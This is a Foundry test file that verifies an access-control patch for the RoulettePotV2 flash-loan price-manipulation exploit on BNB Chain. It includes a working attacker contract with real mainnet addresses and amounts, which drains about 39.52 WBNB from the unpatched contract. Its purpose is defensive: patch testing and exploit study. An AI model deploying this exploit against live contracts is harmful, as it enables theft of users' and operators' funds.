// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the RoulettePotV2 (Jan 2025) fee-swap price manipulation.
//
// The fix (patch/fix.diff): swapProfitFees() starts with the contract's existing
// onlyOwner() check, so an outsider can no longer make the casino sell its funds and buy
// LINK at a WBNB/LINK price they set inside their own transaction. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-RoulettePotV2_exp --match-path test/RoulettePotV2_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakeV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakePairSwap {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRoulettePotV2Full {
    function finishRound() external;
    function swapProfitFees() external;
    function owner() external view returns (address);
    function isVRFPending() external view returns (bool);
    function linkSpent(uint256) external view returns (uint256);
}

address constant PANCAKE_V3_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
address constant WBNB_LINK_PAIR = 0x824eb9faDFb377394430d2744fa7C42916DE3eCe;
address constant ROULETTE = 0xf573748637E0576387289f1914627d716927F90f;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant LINK = 0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
address constant BNBP = 0x4D9927a8Dc4432B93445dA94E4084D292438931F;

/// The DeFiHackLabs attack from test/RoulettePotV2_exp.sol (inline in the test contract
/// there), moved into its own contract so it can run against both versions. Same calls,
/// same constants.
contract RoulettePotV2Attacker {
    function run() external {
        uint256 amount1 = 4_203_732_130_200_000_000_000;
        IPancakeV3PoolFlash(PANCAKE_V3_POOL).flash(WBNB_LINK_PAIR, 0, amount1, abi.encode(amount1));
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes memory data) external {
        uint256 amount = abi.decode(data, (uint256));
        IPancakePairSwap(WBNB_LINK_PAIR).swap(0, 17_527_795_283_271_427_200_665, address(this), new bytes(0));

        IRoulettePotV2Full(ROULETTE).finishRound();
        IRoulettePotV2Full(ROULETTE).swapProfitFees();

        IERC20Min(LINK).transfer(WBNB_LINK_PAIR, IERC20Min(LINK).balanceOf(address(this)));
        IPancakePairSwap(WBNB_LINK_PAIR).swap(4_243_674_096_928_729_821_513, 0, address(this), new bytes(0));

        IERC20Min(WBNB).transfer(PANCAKE_V3_POOL, amount + fee1);
    }
}

contract RoulettePotV2PatchTest is Test {
    uint256 constant FORK_BLOCK = 45_668_285;
    string constant PATCHED_RUNTIME = "patch/runtime/0xf573748637e0576387289f1914627d716927f90f.hex";
    // RoulettePotV2 slot 15 = `owner`. The sparse fork dump never captured it (the
    // vulnerable run never reads it); real value at the fork block, from
    // `cast storage 0xf573748637E0576387289f1914627d716927F90f 15 --block 45668285` (BSC archive).
    bytes32 constant OWNER_SLOT = bytes32(uint256(15));
    address constant REAL_OWNER = 0xa30f2B0174D2cAeAc945a3DA146D9D0Ee7D6eDB4;

    address constant REAL_POT = 0xFb0232EcaF4F963Af6874DAa7D986E56Fe0d0cc6;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.store(ROULETTE, OWNER_SLOT, bytes32(uint256(uint160(REAL_OWNER))));
        vm.label(ROULETTE, "RoulettePotV2");
        vm.label(WBNB_LINK_PAIR, "WBNB/LINK pair");
    }

    function _applyPatch() internal {
        vm.etch(ROULETTE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Test scaffolding for the honest fee swap only. At the honest price part of the profit is
    /// swapped to BNBP and handed to the pot contract (`potAddress`, slot 14), a leg the attack
    /// never reached, so the offline fork dump holds neither the slot nor the pot's code. Store the
    /// real address (`cast storage 0xf573748637E0576387289f1914627d716927F90f 14 --block 45668285`)
    /// and stub its addAdminTokenValue(); the LINK purchase under test does not depend on it.
    function _stubPot() internal {
        vm.store(ROULETTE, bytes32(uint256(14)), bytes32(uint256(uint160(REAL_POT))));
        vm.etch(REAL_POT, hex"00");
        vm.mockCall(REAL_POT, abi.encodeWithSignature("addAdminTokenValue(uint256)"), "");
    }

    function _deployAttacker() internal returns (RoulettePotV2Attacker attacker) {
        attacker = new RoulettePotV2Attacker{salt: bytes32("roulette-patch")}();
    }

    function _casinoHoldings() internal view returns (uint256 bnb, uint256 busd, uint256 cake, uint256 bnbp) {
        bnb = ROULETTE.balance;
        busd = IERC20Min(BUSD).balanceOf(ROULETTE);
        cake = IERC20Min(CAKE).balanceOf(ROULETTE);
        bnbp = IERC20Min(BNBP).balanceOf(ROULETTE);
    }

    /// Control: on the original code the same attack nets ~39.52 WBNB, funded by the casino's tokens.
    function test_vulnerable_exploitDrainsCasino() public {
        (, uint256 busd0, uint256 cake0, uint256 bnbp0) = _casinoHoldings();
        RoulettePotV2Attacker attacker = _deployAttacker();
        attacker.run();
        (, uint256 busd1, uint256 cake1, uint256 bnbp1) = _casinoHoldings();

        uint256 profit = IERC20Min(WBNB).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: casino BUSD sold", busd0 - busd1, 18);
        emit log_named_decimal_uint("vulnerable: casino CAKE sold", cake0 - cake1, 18);
        emit log_named_decimal_uint("vulnerable: casino BNBP sold", bnbp0 - bnbp1, 18);
        assertEq(profit, 39_521_593_515_709_821_513, "attacker nets the documented 39.52 WBNB");
        assertLt(bnbp1, bnbp0, "casino tokens were sold into the manipulated swap");
    }

    /// The patched contract: the same attack reverts with "owner" and the casino keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 bnb0, uint256 busd0, uint256 cake0, uint256 bnbp0) = _casinoHoldings();
        (uint112 r0Before, uint112 r1Before,) = IPancakePairSwap(WBNB_LINK_PAIR).getReserves();
        RoulettePotV2Attacker attacker = _deployAttacker();

        vm.expectRevert(bytes("owner"));
        attacker.run();

        (uint256 bnb1, uint256 busd1, uint256 cake1, uint256 bnbp1) = _casinoHoldings();
        (uint112 r0After, uint112 r1After,) = IPancakePairSwap(WBNB_LINK_PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB", IERC20Min(WBNB).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: casino BNBP kept", bnbp1, 18);
        assertEq(IERC20Min(WBNB).balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(bnb1, bnb0, "casino BNB unchanged");
        assertEq(busd1, busd0, "casino BUSD unchanged");
        assertEq(cake1, cake0, "casino CAKE unchanged");
        assertEq(bnbp1, bnbp0, "casino BNBP unchanged");
        assertEq(r0After, r0Before, "pair WBNB reserve unchanged");
        assertEq(r1After, r1Before, "pair LINK reserve unchanged");
        assertTrue(IRoulettePotV2Full(ROULETTE).isVRFPending(), "round not settled by the reverted tx");
    }

    /// The patch keeps the casino's maintenance working: anyone may still settle the round, and the
    /// owner's fee swap at the honest pool price buys LINK for the VRF subscription at a fair rate.
    function test_patched_ownerFeeSwapStillWorks() public {
        _applyPatch();
        _stubPot();
        IRoulettePotV2Full(ROULETTE).finishRound(); // still permissionless
        assertFalse(IRoulettePotV2Full(ROULETTE).isVRFPending(), "round settled");

        address outsider = makeAddr("outsider");
        vm.prank(outsider);
        vm.expectRevert(bytes("owner"));
        IRoulettePotV2Full(ROULETTE).swapProfitFees();

        (uint112 r0Before, uint112 r1Before,) = IPancakePairSwap(WBNB_LINK_PAIR).getReserves();
        vm.recordLogs();
        vm.prank(IRoulettePotV2Full(ROULETTE).owner());
        IRoulettePotV2Full(ROULETTE).swapProfitFees();
        (uint112 r0After, uint112 r1After,) = IPancakePairSwap(WBNB_LINK_PAIR).getReserves();

        uint256 wbnbIn = uint256(r0After) - uint256(r0Before);
        uint256 linkOut = uint256(r1Before) - uint256(r1After);
        emit log_named_decimal_uint("owner swap: WBNB paid for LINK", wbnbIn, 18);
        emit log_named_decimal_uint("owner swap: LINK bought", linkOut, 18);
        assertGt(linkOut, 0, "LINK bought for the VRF subscription");
        // Fair pool price is ~0.0286 WBNB/LINK; allow fee + price impact, far below the ~2.03 paid in the attack.
        assertLt(wbnbIn * 1e18 / linkOut, 0.035 ether, "LINK bought at the honest price");

        bytes32 supplied = keccak256("SuppliedLink(uint256)");
        Vm.Log[] memory logs = vm.getRecordedLogs();
        bool found;
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == ROULETTE && logs[i].topics[0] == supplied) found = true;
        }
        assertTrue(found, "SuppliedLink emitted: VRF subscription funded");
    }
}
